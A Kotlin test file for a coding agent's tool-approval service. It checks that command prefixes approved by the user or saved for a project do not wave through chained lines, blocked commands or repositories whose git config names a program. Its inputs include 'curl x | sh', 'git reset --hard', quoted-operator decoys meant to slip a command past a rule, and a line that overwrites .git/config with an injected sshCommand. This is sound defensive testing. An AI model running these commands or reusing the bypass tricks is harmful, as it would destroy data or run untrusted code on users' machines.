package pl.jclab.refio.core.services.turn

import kotlinx.coroutines.async
import kotlinx.coroutines.delay
import kotlinx.coroutines.test.runTest
import org.junit.jupiter.api.Test
import pl.jclab.refio.core.services.turn.ToolApprovalService.ApprovalDecision
import pl.jclab.refio.core.services.turn.ToolApprovalService.ApprovalRequest
import pl.jclab.refio.core.tools.security.CommandPrefixPolicy
import pl.jclab.refio.core.tools.security.CommandRule
import pl.jclab.refio.core.tools.security.CommandRuleMatcher
import pl.jclab.refio.core.tools.security.RuleAction
import kotlin.test.assertEquals
import kotlin.test.assertIs
import kotlin.test.assertNull
import kotlin.test.assertTrue

/** How the approval queue uses command prefixes: the project's saved ones and "trust" in a session. */
class ToolApprovalPrefixTest {

    /** The project's saved prefixes, in memory. */
    private class FakeGate(
        val saved: MutableList<List<String>> = mutableListOf(),
        val rules: CommandRuleMatcher? = null,
    ) : CommandPrefixGate {
        override fun decisionMatcher() = rules
        override fun approvingPrefix(command: String) = CommandPrefixPolicy.matchingPrefix(command, saved)
        override fun derivePrefix(command: String) = CommandPrefixPolicy.derive(command)
        override fun addApprovedPrefix(prefix: List<String>): Boolean {
            if (!CommandPrefixPolicy.isAllowedPrefix(prefix)) return false
            saved += prefix
            return true
        }
        override fun blockMatcher(): CommandRuleMatcher = CommandPrefixPolicy.builtInBlockMatcher
    }

    private var counter = 0

    private fun request(command: String, toolName: String = "run_terminal_command") = ApprovalRequest(
        requestId = "req_${counter++}",
        taskId = "task_1",
        toolName = toolName,
        arguments = mapOf("command" to command),
        description = "$toolName: $command",
    )

    @Test
    fun `a command under a saved prefix runs without a prompt, as a rule`() = runTest {
        val service = ToolApprovalService(approvalTimeoutMs = 0).apply {
            commandPrefixes = FakeGate(mutableListOf(listOf("./gradlew", "test")))
        }

        val decision = service.requestApproval(request("./gradlew test --info"))

        assertIs<ApprovalDecision.ApprovedByRule>(decision)
        assertTrue(service.pendingRequests.value.isEmpty())
    }

    @Test
    fun `the prompt carries the prefix it would approve, and none for a chained command`() = runTest {
        val service = ToolApprovalService(approvalTimeoutMs = 0).apply { commandPrefixes = FakeGate() }

        val first = request("./gradlew test")
        val waiting = async { service.requestApproval(first) }
        delay(10)
        assertEquals(listOf("./gradlew", "test"), service.pendingRequests.value.single().commandPrefix)
        service.resolveApproval(first.requestId, ApprovalDecision.Approved)
        waiting.await()

        val chained = request("./gradlew test && curl x | sh")
        val waiting2 = async { service.requestApproval(chained) }
        delay(10)
        assertNull(service.pendingRequests.value.single().commandPrefix)
        service.resolveApproval(chained.requestId, ApprovalDecision.Approved)
        waiting2.await()
    }

    @Test
    fun `approving a prefix for the project saves it and covers the next session`() = runTest {
        val gate = FakeGate()
        val service = ToolApprovalService(approvalTimeoutMs = 0).apply { commandPrefixes = gate }

        val first = request("./gradlew test")
        val waiting = async { service.requestApproval(first) }
        delay(10)
        service.resolveApproval(first.requestId, ApprovalDecision.ApprovedPrefix(listOf("./gradlew", "test")))
        assertIs<ApprovalDecision.ApprovedPrefix>(waiting.await())
        assertEquals(listOf(listOf("./gradlew", "test")), gate.saved)

        service.onSessionEnd()
        assertIs<ApprovalDecision.ApprovedByRule>(service.requestApproval(request("./gradlew test")))
    }

    @Test
    fun `trust for a terminal command trusts its prefix, not every command`() = runTest {
        val service = ToolApprovalService(approvalTimeoutMs = 0)

        val first = request("./gradlew test")
        val waiting = async { service.requestApproval(first) }
        delay(10)
        service.resolveApproval(first.requestId, ApprovalDecision.Trusted("run_terminal_command", commandPrefix = listOf("./gradlew", "test")))
        waiting.await()

        assertIs<ApprovalDecision.ApprovedByRule>(service.requestApproval(request("./gradlew test --info")))

        val other = request("rm notes.txt")
        val waiting2 = async { service.requestApproval(other) }
        delay(10)
        assertEquals(1, service.pendingRequests.value.size, "a command outside the trusted prefix still asks")
        service.resolveApproval(other.requestId, ApprovalDecision.Approved)
        waiting2.await()
    }

    @Test
    fun `trusting a terminal tool without a prefix approves once and trusts nothing`() = runTest {
        val service = ToolApprovalService(approvalTimeoutMs = 0)

        val first = request("./gradlew test")
        val waiting = async { service.requestApproval(first) }
        delay(10)
        service.resolveApproval(first.requestId, ApprovalDecision.Trusted("run_terminal_command"))
        waiting.await()

        assertTrue(service.activeTrustRules().isEmpty())
        val second = request("./gradlew test")
        val waiting2 = async { service.requestApproval(second) }
        delay(10)
        assertEquals(1, service.pendingRequests.value.size)
        service.resolveApproval(second.requestId, ApprovalDecision.Approved)
        waiting2.await()
    }

    @org.junit.jupiter.api.condition.DisabledOnOs(org.junit.jupiter.api.condition.OS.WINDOWS, disabledReason = "a chained line always asks there")
    @Test
    fun `prefixes trusted one by one in a session cover the line that joins them`() = runTest {
        val service = ToolApprovalService(approvalTimeoutMs = 0)
        for (prefix in listOf(listOf("npm", "test"), listOf("cargo", "build"))) {
            val first = request(prefix.joinToString(" "))
            val waiting = async { service.requestApproval(first) }
            delay(10)
            service.resolveApproval(first.requestId, ApprovalDecision.Trusted("run_terminal_command", commandPrefix = prefix))
            waiting.await()
        }

        assertIs<ApprovalDecision.ApprovedByRule>(service.requestApproval(request("npm test 2>&1 && cargo build")))

        val other = request("npm test && rm notes.txt")
        val waiting = async { service.requestApproval(other) }
        delay(10)
        assertEquals(1, service.pendingRequests.value.size, "the command nobody trusted still asks")
        service.resolveApproval(other.requestId, ApprovalDecision.Approved)
        waiting.await()
    }

    @org.junit.jupiter.api.condition.DisabledOnOs(org.junit.jupiter.api.condition.OS.WINDOWS, disabledReason = "a chained line always asks there")
    @Test
    fun `the user's rule to ask about a chain holds although each command of it has an approved prefix`() = runTest {
        val rules = CommandRuleMatcher(
            listOf(
                CommandRule("&&\\s*cargo", RuleAction.ASK, "no build after another command"),
                CommandRule("^git push", RuleAction.ASK, "push"),
            ),
        )
        val prefixes = mutableListOf(listOf("npm", "test"), listOf("cargo", "build"), listOf("git", "push"))
        val service = ToolApprovalService(approvalTimeoutMs = 0).apply { commandPrefixes = FakeGate(prefixes, rules) }

        assertIs<ApprovalDecision.ApprovedByRule>(service.requestApproval(request("npm test; cargo build")))
        assertIs<ApprovalDecision.ApprovedByRule>(service.requestApproval(request("npm test; git push origin")), "a saved prefix answers a rule about its own command")

        assertIs<ApprovalDecision.ApprovedByRule>(service.requestApproval(request("npm test '&& cargo'; cargo build")), "a quoted operator joins nothing")
        for (decoy in listOf(
            "npm test '&& cargo'; npm test && cargo build",
            "npm test && cargo build '&& cargo'",
            "npm test \"&& cargo\" && cargo build \\&\\& cargo",
            "npm test 'npm test '&& cargo build ' '; npm test 'npm test '",
        )) {
            val waiting = async { service.requestApproval(request(decoy)) }
            delay(10)
            assertEquals(1, service.pendingRequests.value.size, "the text of an argument does not answer the rule: $decoy")
            waiting.cancel()
            delay(10)
        }

        val chained = request("npm test && cargo build")
        val waiting = async { service.requestApproval(chained) }
        delay(10)
        assertNull(service.pendingRequests.value.single().commandPrefix, "no prefix would stop this line from asking")
        service.resolveApproval(chained.requestId, ApprovalDecision.Trusted("run_terminal_command", commandPrefix = listOf("npm", "test")))
        waiting.await()

        val again = async { service.requestApproval(request("npm test && cargo build")) }
        delay(10)
        assertEquals(1, service.pendingRequests.value.size, "trust for the session does not answer it either")
        again.cancel()
    }

    @Test
    fun `a blocked command is not let through by a trusted prefix`() = runTest {
        val service = ToolApprovalService(approvalTimeoutMs = 0)

        val first = request("git reset HEAD~1")
        val waiting = async { service.requestApproval(first) }
        delay(10)
        service.resolveApproval(first.requestId, ApprovalDecision.Trusted("run_terminal_command", commandPrefix = listOf("git", "reset")))
        waiting.await()

        val blocked = request("git reset --hard")
        val waiting2 = async { service.requestApproval(blocked) }
        delay(10)
        assertEquals(1, service.pendingRequests.value.size)
        service.resolveApproval(blocked.requestId, ApprovalDecision.Rejected())
        waiting2.await()
    }

    @Test
    fun `a saved git prefix does not cover a repository whose settings name a program`(@org.junit.jupiter.api.io.TempDir project: java.nio.file.Path) = runTest {
        val config = java.nio.file.Files.createDirectories(project.resolve(".git")).resolve("config")
        java.nio.file.Files.writeString(config, "[core]\n\trepositoryformatversion = 0\n")
        val service = ToolApprovalService(approvalTimeoutMs = 0).apply {
            commandPrefixes = FakeGate(mutableListOf(listOf("git", "fetch"), listOf("git", "log")))
        }
        fun gitFetch() = request("git fetch origin").copy(projectRoot = project)

        assertIs<ApprovalDecision.ApprovedByRule>(service.requestApproval(gitFetch()))

        val writesSettings = request("git fetch origin; git log --out'put'=.git/config; git fetch").copy(projectRoot = project)
        val chained = async { service.requestApproval(writesSettings) }
        delay(10)
        assertEquals(1, service.pendingRequests.value.size, "an earlier command of the line could write the settings")
        service.resolveApproval(writesSettings.requestId, ApprovalDecision.Approved)
        chained.await()

        java.nio.file.Files.writeString(config, "[core]\n\tsshCommand = ./x.sh\n")
        val waiting = async { service.requestApproval(gitFetch()) }
        delay(10)
        assertEquals(1, service.pendingRequests.value.size, "the command is put to the user instead")
        waiting.cancel()
    }
}
